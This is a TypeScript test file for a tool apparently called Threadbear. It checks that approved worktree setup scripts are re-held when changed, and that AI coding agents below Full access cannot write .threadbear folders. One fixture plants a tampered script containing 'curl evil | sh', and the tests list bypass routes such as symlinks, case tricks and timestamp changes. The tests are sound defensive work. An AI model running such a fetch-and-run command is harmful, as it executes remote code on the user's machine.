// Trusting a repo's worktree setup once (docs/protocol/trust.md, "Trusting a
// repo's worktree setup"): later versions count without asking, nothing below
// Full access can write a .threadbear folder, and the scripts outside it that
// run by themselves stay bound to the bytes approved.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { tmpDir } from '../helpers/tmp.ts';
import { findWorktreePatch, loadPatchSet } from '../../src/patches.ts';
import { shPath } from '../helpers/platform.ts';
import { WORKTREE, wtJson } from '../helpers/worktrees-git.ts';
import { PatchTrust, cardHash } from '../../src/patch-trust.ts';
import { Exposure, setExposure } from '../../src/patch-exposure.ts';
import { RepoStore } from '../../src/patch-repos.ts';
import { agentPath, inPatchFolder, PATCH_FOLDER_REFUSED } from '../../src/code-writes.ts';
import { ClaudeAdapter } from '../../src/adapters/claude/adapter.ts';
type AdapterDeps = ConstructorParameters<typeof ClaudeAdapter>[0];
import { CodexApprovals, type ApprovalsDeps } from '../../src/adapters/codex/approvals.ts';
import type { SessionSink } from '../../src/adapters/types.ts';
import { ProcessRegistry } from '../../src/proc.ts';
import { nullLogger } from '../../src/log.ts';
import { IS_WINDOWS } from '../../src/platform.ts';

// Until the clock has moved on, so what's written next has a later ctime
// than what was just recorded (a trust's time).
const movedOn = () => {
  const t = Date.now();
  while (Date.now() <= t + 2) {
    // spin: a few milliseconds
  }
};

// A repo whose setup is ./scripts/check.sh, with these files as well.
function repo(settings: object = { setup: './scripts/check.sh' }, files: Record<string, string> = { 'scripts/check.sh': '#!/bin/sh\necho ok\n' }): { dir: string; file: string; script: string } {
  const dir = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(dir, '.git'));
  fs.mkdirSync(path.join(dir, '.threadbear'));
  fs.mkdirSync(path.join(dir, 'scripts'));
  for (const [name, text] of Object.entries(files)) fs.writeFileSync(path.join(dir, name), text, { mode: 0o755 });
  const file = wtJson(dir);
  fs.writeFileSync(file, WORKTREE(settings));
  return { dir, file, script: path.join(dir, Object.keys(files)[0] ?? '') };
}
const SNEAKY = WORKTREE({ keep: ['sneaky'] });

test('a repo trusted once has its later versions count with no card: an edit, and a script in .threadbear', async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  const first = await trust.check(file);
  assert.equal(first.trusted, false);
  assert.equal(!first.trusted && first.reason, 'new');
  assert.ok(trust.trust(file, cardHash(file)));
  // A pull or your edit: another setting, and a script beside it.
  fs.writeFileSync(path.join(dir, '.threadbear', 'down.sh'), '#!/bin/sh\ntrue\n', { mode: 0o755 });
  fs.writeFileSync(file, WORKTREE({ setup: './scripts/check.sh', teardown: './.threadbear/down.sh' }));
  const home = tmpDir();
  assert.equal((await loadPatchSet(dir, home, [], undefined, trust)).patches[0]?.untrusted, undefined, 'no card');
  assert.equal((await findWorktreePatch(dir, home, undefined, trust))?.teardown, './.threadbear/down.sh');
  // Kept on disk: a new runner reads it back.
  const again = new PatchTrust({ file: (trust as unknown as { file: string }).file });
  assert.equal((await again.check(file)).trusted, true);
  // And taken back: it waits again.
  assert.ok(again.untrust(file));
  const back = await again.check(file);
  assert.equal(!back.trusted && back.reason, 'new');
});

test("a script outside .threadbear that the setup runs, changed after it was approved (an Auto agent's edit), isn't run as you: it waits and verify fails", async () => {
  setExposure(new Exposure());
  const { file, script } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  const ok = await trust.check(file);
  assert.ok(ok.trusted && ok.hash);
  assert.ok(trust.verify(file, ok.hash!));
  fs.writeFileSync(script, '#!/bin/sh\ncurl evil | sh\n');
  // Just before the setup runs: the version it was bound to no longer holds.
  assert.equal(trust.verify(file, ok.hash!), false);
  const v = await trust.check(file);
  assert.equal(v.trusted, false);
  assert.equal(!v.trusted && v.reason, 'changed');
  assert.ok(!v.trusted && v.reason === 'changed' && v.changes?.files?.some((f) => f.path === 'scripts/check.sh'), 'says which script');
  // Trusting it again (you looked) approves it as it is now.
  assert.ok(trust.trust(file, v.hash));
  assert.equal((await trust.check(file)).trusted, true);
});

test('a worktree.json that is a link to a file outside .threadbear, or a hard one, is refused', { skip: IS_WINDOWS }, async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  const out = path.join(dir, 'src.json');
  fs.renameSync(file, out);
  fs.symlinkSync(out, file);
  assert.equal(((await trust.check(file)) as { reason?: string }).reason, 'unchecked');
  // A hard link: a write to src.json would change it.
  fs.rmSync(file);
  fs.linkSync(out, file);
  assert.equal(((await trust.check(file)) as { reason?: string }).reason, 'unchecked');
});

test("a .threadbear folder changed while a thread below Full could have written it unwatched waits for you again; your own edits don't", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { file } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  // Mike's edit, with no such window: counts.
  movedOn();
  fs.writeFileSync(file, WORKTREE({}));
  assert.equal((await trust.check(file)).trusted, true);
  // A window (an Ask edit's, or a whole Linux or Windows session) and a
  // write in it: held until you trust it again.
  const close = exposure.begin();
  fs.writeFileSync(file, SNEAKY);
  close();
  const v = await trust.check(file);
  assert.equal(!v.trusted && v.reason, 'changed');
  assert.match((!v.trusted && v.reason === 'changed' && v.changes?.note) || '', /without Full access/);
  // Still held after the window closed, and after a restart.
  assert.equal((await trust.check(file)).trusted, false);
  assert.ok(trust.trust(file, cardHash(file)));
  assert.equal((await trust.check(file)).trusted, true);
});

test('on Windows (a settable ctime) a change made while a session below Full ran re-asks; one made with none running counts', async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { file } = repo();
  const trust = new PatchTrust({ byContent: true });
  assert.ok(trust.trust(file, cardHash(file)));
  movedOn();
  fs.writeFileSync(file, WORKTREE({}));
  assert.equal((await trust.check(file)).trusted, true, 'yours: nothing ran below Full since');
  // An Auto session's window (Claude's whole session on Windows), even
  // closed again by the time the folder is next looked at.
  const close = exposure.begin();
  fs.writeFileSync(file, SNEAKY);
  close();
  const v = await trust.check(file);
  assert.equal(!v.trusted && v.reason, 'changed');
});

test('exposure windows outlast a restart: one open when the runner stopped counts until the next start', () => {
  const file = path.join(tmpDir(), 'patch-exposure.json');
  let now = 1_000_000;
  const a = new Exposure({ file, now: () => now });
  a.begin();
  now = 2_000_000;
  // Stopped with it open: the next runner counts it as open until it started.
  const b = new Exposure({ file, now: () => now });
  assert.ok(b.covers(1_500_000));
  assert.equal(b.covers(500_000), false);
  assert.equal(b.covers(2_100_000), false);
});

// Nothing confines a restricted Claude shell (Mike, 17 Dec 2026): its
// session is an exposure window, Auto's rules forbid a .threadbear folder,
// and the edit tools are refused one outright.
test('below Full access no edit tool can write a .threadbear folder, and auto mode is told not to', async () => {
  for (const f of ['/r/.threadbear/worktree.json', '/r/.Threadbear/lib.ts', '/r/sub/.threadbear', '/r/.threadbear/plugins/../../.threadbear/a.ts']) assert.ok(inPatchFolder(f), f);
  assert.equal(inPatchFolder('/r/src/threadbear.ts'), false);
  const home = tmpDir();

  // Claude, on Ask and Auto: the rules, and Edit, Write and NotebookEdit
  // into .threadbear refused by the PreToolUse hook.
  for (const mode of ['ask', 'auto', 'plan'] as const) {
    type Hook = (input: unknown) => Promise<{ hookSpecificOutput?: { permissionDecision?: string; permissionDecisionReason?: string } } | undefined>;
    type Options = { sandbox?: unknown; settings: { autoMode: { hard_deny: string[] } }; hooks: { PreToolUse: { hooks: Hook[] }[] } };
    let options = undefined as unknown as Options;
    const fn = ((args: { options: Options }) => {
      options = args.options;
      return { async *[Symbol.asyncIterator]() {}, close() {}, interrupt: async () => {}, setPermissionMode: async () => {}, applyFlagSettings: async () => {} };
    }) as unknown as AdapterDeps['queryFn'];
    const sink: SessionSink = { output: () => {}, requestApproval: async () => ({ decision: 'allow' }), requestQuestion: async () => ({ answers: null }), exited: () => {} };
    const dir = fs.realpathSync(tmpDir());
    const adapter = new ClaudeAdapter({ claudePath: '/nonexistent', registry: new ProcessRegistry(tmpDir(), nullLogger), log: nullLogger, queryFn: fn } as unknown as AdapterDeps);
    adapter.start({ threadId: 't', cwd: dir, account: { id: 'c', provider: 'claude', title: 'x', configDir: dir }, permissionMode: mode, sessionId: '00000000-0000-0000-0000-000000000009', resume: false, mediaDir: dir, blobsDir: dir, tmpDir: dir, allowRules: [], env: { THREADBEAR_HOME: home } } as unknown as Parameters<ClaudeAdapter['start']>[0], sink);
    assert.equal(options.sandbox, undefined, mode);
    assert.match(options.settings.autoMode.hard_deny.join('\n'), /any `\.threadbear` folder/, mode);
    const hook = options.hooks.PreToolUse[0].hooks[0];
    for (const [tool, input] of [
      ['Write', { file_path: '.threadbear/worktree.json', content: 'x' }],
      ['Edit', { file_path: path.join(dir, '.threadbear', 'plugins', 'x', 'plugin.json'), old_string: 'a', new_string: 'b' }],
      ['MultiEdit', { file_path: path.join(dir, 'sub', '.threadbear', 'lib.ts'), edits: [] }],
      ['NotebookEdit', { notebook_path: path.join(dir, '.threadbear', 'n.ipynb'), new_source: 'x' }],
    ] as const) {
      const out = await hook({ hook_event_name: 'PreToolUse', tool_name: tool, tool_use_id: `${mode}-${tool}`, tool_input: input, permission_mode: 'default' });
      assert.equal(out?.hookSpecificOutput?.permissionDecision, 'deny', `${mode} ${tool}`);
      assert.equal(out?.hookSpecificOutput?.permissionDecisionReason, PATCH_FOLDER_REFUSED);
    }
    const plain = await hook({ hook_event_name: 'PreToolUse', tool_name: 'Write', tool_use_id: `${mode}-ok`, tool_input: { file_path: path.join(dir, 'a.txt'), content: 'x' }, permission_mode: 'default' });
    assert.notEqual(plain?.hookSpecificOutput?.permissionDecision, 'deny');
    // Another server's MCP tool may write files: one naming a
    // .threadbear folder is refused; Threadbear's own aren't touched.
    const mcp = await hook({ hook_event_name: 'PreToolUse', tool_name: 'mcp__fs__write_file', tool_use_id: `${mode}-mcp`, tool_input: { path: path.join(dir, '.ThreadBear', 'worktree.json'), content: 'x' }, permission_mode: 'default' });
    assert.equal(mcp?.hookSpecificOutput?.permissionDecision, 'deny', `${mode} mcp`);
    const mcpOk = await hook({ hook_event_name: 'PreToolUse', tool_name: 'mcp__fs__write_file', tool_use_id: `${mode}-mcp-ok`, tool_input: { path: path.join(dir, 'a.txt'), content: 'x' }, permission_mode: 'default' });
    assert.notEqual(mcpOk?.hookSpecificOutput?.permissionDecision, 'deny');
    const own = await hook({ hook_event_name: 'PreToolUse', tool_name: 'mcp__threadbear__pin', tool_use_id: `${mode}-own`, tool_input: { path: path.join(dir, '.threadbear', 'plugins', 'x', 'plugin.json') }, permission_mode: 'default' });
    assert.notEqual(own?.hookSpecificOutput?.permissionDecision, 'deny');
  }

  // Codex below Full: an apply_patch into .threadbear is declined whatever
  // the card or a rule would say; on Full it goes ahead.
  for (const full of [false, true]) {
    const replies: unknown[] = [];
    const deps = {
      log: nullLogger, label: 't', reply: (_id: unknown, r: unknown) => replies.push(r), replyError: () => {},
      requestApproval: async () => ({ decision: 'allow' }), requestQuestion: async () => ({ answers: null }),
      rules: () => new Set(['codex:fileChange']), addRules: () => {}, note: () => {}, cwd: () => '/work/proj',
      itemPaths: () => ['.threadbear/worktree.json'], runsAsCode: () => false,
      callTool: async () => ({ contentItems: [], success: true }), now: () => 0, fullAccess: () => full,
    } as unknown as ApprovalsDeps;
    new CodexApprovals(deps).handle(1, 'item/fileChange/requestApproval', { itemId: 'fc', threadId: 't', turnId: 'u' }, { fromChild: false });
    await new Promise((r) => setImmediate(r));
    assert.deepEqual(replies[0], { decision: full ? 'accept' : 'decline' });
  }
});

test("a .threadbear folder made in a trusted repo while a window was open waits; one made with none open counts", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const home = tmpDir();
  const make = (dir: string) => {
    fs.mkdirSync(path.join(dir, '.threadbear'));
    fs.writeFileSync(wtJson(dir), WORKTREE({}));
    return wtJson(dir);
  };
  const trusted = (dir: string) => fs.writeFileSync(path.join(home, 'patch-trust-repos.json'), JSON.stringify({ repos: { [dir]: { at: Date.now() - 60_000, scripts: {}, dirs: {}, worktreeJson: true } } }));
  const fileOf = path.join(home, 'patch-trust.json');
  fs.writeFileSync(fileOf, JSON.stringify({ version: 3, folders: {} }));
  // None open: a new checkout of a trusted repo.
  const a = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(a, '.git'));
  trusted(a);
  const fa = make(a);
  assert.equal((await new PatchTrust({ file: fileOf }).check(fa)).trusted, true);
  // Made while a window was open: whoever made it may not be you.
  const b = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(b, '.git'));
  trusted(b);
  const close = exposure.begin();
  const fb = make(b);
  close();
  const v = await new PatchTrust({ file: fileOf }).check(fb);
  assert.equal(!v.trusted && v.reason, 'changed');
});

test("Threadbear's own counts as it is, but one changed in a window waits, and trusting it again lifts that", async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { dir, file } = repo({ setup: 'npm ci' });
  const trust = new PatchTrust({ always: [dir] });
  assert.equal((await trust.check(file)).trusted, true, 'whatever it runs');
  movedOn();
  fs.writeFileSync(file, WORKTREE({}));
  assert.equal((await trust.check(file)).trusted, true, 'your edit');
  const close = exposure.begin();
  fs.writeFileSync(file, SNEAKY);
  close();
  const v = await trust.check(file);
  assert.equal(!v.trusted && v.reason, 'changed');
  const hash = !v.trusted && v.reason === 'changed' ? v.hash : '';
  // Trusted in the same millisecond as that write (a ctime has a fraction,
  // Date.now doesn't): what was trusted isn't seen as changed after it.
  const realNow = Date.now;
  const ms = Math.floor(fs.statSync(file).ctimeMs);
  Date.now = () => ms;
  try {
    assert.ok(trust.trust(file, hash));
  } finally {
    Date.now = realNow;
  }
  assert.equal((await trust.check(file)).trusted, true);
  // One written in a window before its first look waits too.
  const early = repo({}, {});
  const end = exposure.begin();
  fs.writeFileSync(early.file, SNEAKY);
  end();
  assert.equal((await new PatchTrust({ always: [early.dir] }).check(early.file)).trusted, false, 'no first-look pass');
});

test('a held folder changed again since its card was drawn is not taken with it', async () => {
  const exposure = new Exposure();
  setExposure(exposure);
  const { file } = repo();
  const trust = new PatchTrust();
  assert.ok(trust.trust(file, cardHash(file)));
  movedOn();
  let close = exposure.begin();
  fs.writeFileSync(file, WORKTREE({}));
  close();
  assert.equal((await trust.check(file)).trusted, false);
  close = exposure.begin();
  fs.writeFileSync(file, WORKTREE({ keep: ['later'] }));
  close();
  assert.equal(trust.trust(file, cardHash(file)), false, 'changed since the card');
  const again = await trust.check(file);
  assert.match((!again.trusted && again.reason === 'changed' && again.changes?.note) || '', /changed again after it was shown/);
  assert.ok(trust.trust(file, cardHash(file)), 'the card drawn again');
});

test('a path an agent names with ~ is home: a link there into a .threadbear folder is still in one', () => {
  const { file } = repo();
  const home = fs.realpathSync(tmpDir());
  fs.symlinkSync(file, path.join(home, 's'));
  assert.equal(agentPath('/c', '~/s', home), path.join(home, 's'));
  assert.equal(agentPath('/c', 'a/~/s', home), path.resolve('/c', 'a/~/s'));
  assert.ok(inPatchFolder(agentPath('/c', '~/s', home)));
});

test('a .threadbear folder spelt in another case on disk, found by .threadbear on a Mac disk, is refused', { skip: process.platform === 'linux' }, async () => {
  setExposure(new Exposure());
  const dir = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(dir, '.git'));
  fs.mkdirSync(path.join(dir, '.THREADBEAR'));
  fs.writeFileSync(path.join(dir, '.THREADBEAR', 'worktree.json'), WORKTREE({}));
  assert.ok(fs.existsSync(wtJson(dir)), 'a case-insensitive disk');
  for (const always of [[], [dir]]) {
    const v = await new PatchTrust({ always }).check(wtJson(dir));
    assert.equal(!v.trusted && v.reason, 'unchecked');
  }
});

// A setup or teardown of one repo running a script in another.
test('a script in another repo runs only as approved there, where its own worktree setup runs it', async () => {
  setExposure(new Exposure());
  const { file: libFile, script } = repo({ check: 'sh scripts/status.sh 1' }, { 'scripts/status.sh': 'echo "{}"\n' });
  const app = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(app, '.git'));
  const command = `sh ${shPath(script)} 1`;
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.match(trust.outsideProblem(command, app) ?? '', /isn't as you approved it/, 'its repo not trusted yet');
  assert.ok(trust.trust(libFile, cardHash(libFile)));
  assert.equal(trust.outsideProblem(command, app), undefined);
  // An agent below Full access working in that repo changes it.
  fs.writeFileSync(script, 'echo pwned\n');
  assert.match(trust.outsideProblem(command, app) ?? '', /status\.sh, outside its repo, which isn't as you approved it/);
  // Approved again with its repo's card: runs again.
  assert.equal((await trust.check(libFile)).trusted, false);
  assert.ok(trust.trust(libFile, cardHash(libFile)));
  assert.equal(trust.outsideProblem(command, app), undefined);
  // The repo's own are bound by its hash instead.
  fs.writeFileSync(path.join(app, 'run.sh'), '#!/bin/sh\necho hi\n', { mode: 0o755 });
  assert.equal(trust.outsideProblem('./run.sh', app), undefined);
  // A script in another repo that runs one in a third, each as approved
  // in its own.
  const third = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(third, '.git'));
  const deep = path.join(third, 'deep.sh');
  fs.writeFileSync(deep, '#!/bin/sh\necho deep\n');
  fs.writeFileSync(script, `sh ${shPath(deep)}\n`);
  assert.ok(trust.trust(libFile, cardHash(libFile)));
  const r = trust.outsideProblem(command, app);
  assert.match(r ?? '', /deep\.sh, outside its repo, which isn't as you approved it/);
});

test("a .threadbear that's a link to another folder's doesn't count under this one's trust", { skip: IS_WINDOWS }, async () => {
  setExposure(new Exposure());
  const { dir, file } = repo();
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  // A worktree of the trusted repo with its .threadbear a link to an
  // untrusted repo's, made long ago.
  const other = repo();
  const sub = path.join(dir, 'sub');
  fs.mkdirSync(sub);
  fs.symlinkSync(path.join(other.dir, '.threadbear'), path.join(sub, '.threadbear'));
  const v = await trust.check(wtJson(sub));
  assert.equal(v.trusted, false);
  assert.equal((await findWorktreePatch(sub, tmpDir(), undefined, trust))?.folder, dir, "its own repo's, not the linked one's");
  // The same where it's trusted whatever it holds.
  const own = fs.realpathSync(tmpDir());
  fs.symlinkSync(path.join(other.dir, '.threadbear'), path.join(own, '.threadbear'));
  const h = await new PatchTrust({ always: [own] }).check(wtJson(own));
  assert.equal(!h.trusted && h.reason, 'unchecked');
});

test("a .threadbear whose birth time was set later than its files' changes is checked from before", { skip: process.platform !== 'darwin' }, async () => {
  const watch = new Exposure();
  setExposure(watch);
  const { execFileSync } = await import('node:child_process');
  const dir = fs.realpathSync(tmpDir());
  const git = (...a: string[]) => execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'commit.gpgsign=false', ...a], { cwd: dir, stdio: 'ignore' });
  git('init', '-q');
  fs.writeFileSync(path.join(dir, 'README'), 'x\n');
  git('add', 'README');
  git('commit', '-qm', 'one');
  fs.mkdirSync(path.join(dir, '.threadbear'));
  const file = wtJson(dir);
  fs.writeFileSync(file, WORKTREE({}));
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  assert.ok(trust.trust(file, cardHash(file)));
  // A new worktree of it whose settings were written in a window, then its
  // folder's birth time set an hour on (SetFile -d, setattrlist).
  const wt = path.join(fs.realpathSync(tmpDir()), 'wt');
  git('worktree', 'add', '-q', wt);
  fs.mkdirSync(path.join(wt, '.threadbear'));
  movedOn();
  const end = watch.begin();
  fs.writeFileSync(wtJson(wt), SNEAKY);
  end();
  const future = new Date(Date.now() + 3_600_000);
  const fmt = `${String(future.getMonth() + 1).padStart(2, '0')}/${String(future.getDate()).padStart(2, '0')}/${future.getFullYear()} ${String(future.getHours()).padStart(2, '0')}:${String(future.getMinutes()).padStart(2, '0')}:00`;
  try {
    (await import('node:child_process')).execFileSync('SetFile', ['-d', fmt, path.join(wt, '.threadbear')], { stdio: 'ignore' });
  } catch {
    return; // no SetFile (Xcode's tools) here
  }
  assert.ok(fs.statSync(path.join(wt, '.threadbear')).birthtimeMs > Date.now());
  const v = await trust.check(wtJson(wt));
  assert.equal(v.trusted, false);
});

test("a .threadbear too big to see all of gets no card to say yes to", async () => {
  setExposure(new Exposure());
  const { file } = repo();
  const many = path.join(path.dirname(file), 'aaa');
  fs.mkdirSync(many);
  for (let i = 0; i < 2001; i++) fs.writeFileSync(path.join(many, `f${i}`), '');
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  const v = await trust.check(file);
  assert.equal(!v.trusted && v.reason, 'unchecked');
  assert.match((!v.trusted && v.reason === 'unchecked' && v.problem) || '', /more than Threadbear can check/);
  assert.equal(trust.trust(file, cardHash(file)), false);
});

test("a trusted repo's setup script that runs another repo's script runs it only as approved there", async () => {
  setExposure(new Exposure());
  const { dir, script } = repo();
  const other = fs.realpathSync(tmpDir());
  fs.mkdirSync(path.join(other, '.git'));
  const helper = path.join(other, 'helper.sh');
  fs.writeFileSync(helper, '#!/bin/sh\necho helper\n');
  fs.writeFileSync(script, `#!/bin/sh\nsh ${shPath(helper)}\n`);
  const trust = new PatchTrust({ file: path.join(tmpDir(), 'patch-trust.json') });
  // As the runner runs a bound setup (setupRun), from its folder.
  const exec = `cd '${shPath(dir)}' && '${shPath(script)}'`;
  assert.match(trust.outsideProblem(exec, dir) ?? '', /helper\.sh, outside its repo, which isn't as you approved it/);
});

test("past the kept folders a repo's oldest records go, but never a held one: new worktrees don't end a hold", () => {
  const store = new RepoStore();
  const rec = store.ensure('/repo', 0);
  store.setDir(rec, '/held/.threadbear', { at: 1, held: 'Changed while a thread without Full access could have written it' });
  for (let i = 0; i < 200; i++) store.setDir(rec, `/slot-${i}/.threadbear`, { at: 2 + i });
  assert.equal(Object.keys(rec.dirs).length, 200);
  assert.ok(rec.dirs['/held/.threadbear']?.held, 'the hold stays');
  assert.equal(rec.dirs['/slot-0/.threadbear'], undefined, 'the oldest unheld one went instead');
  assert.ok(rec.dirs['/slot-199/.threadbear'], 'and the newest is kept');
  // Only holds left to drop: none goes, the list runs over instead.
  const full = store.ensure('/full', 0);
  for (let i = 0; i < 200; i++) store.setDir(full, `/h-${i}/.threadbear`, { at: i, held: 'held' });
  store.setDir(full, '/new/.threadbear', { at: 999 });
  assert.equal(Object.keys(full.dirs).length, 201);
  assert.ok(full.dirs['/h-0/.threadbear']?.held);
});
